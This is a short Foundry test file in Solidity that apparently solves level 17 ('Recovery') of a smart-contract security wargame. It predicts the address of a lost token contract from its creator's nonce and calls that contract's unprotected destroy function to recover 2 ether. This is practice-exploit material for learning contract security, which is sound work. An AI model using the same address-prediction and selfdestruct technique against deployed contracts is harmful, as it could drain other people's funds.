//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

import "../../src/levels/Level17_Recovery.sol";

contract Level17Test is Test {
    Recovery public recovery;

    SimpleToken public simpleToken;

    function setUp() public {
        vm.deal(address(this), 10 ether);
        recovery = new Recovery();
    }

    function test_Exploit() public {
        recovery.generateToken("narcotechs", 2 ether);
        console.log(address(this));

        address c = vm.computeCreateAddress(address(recovery), 1);
        simpleToken = SimpleToken(payable(c));

        simpleToken.destroy(payable(address(this)));

        assertEq(address(this).balance, 10 ether, "Test Failed");
        assertEq(c.balance, 0, "Test Failed");
    }
}
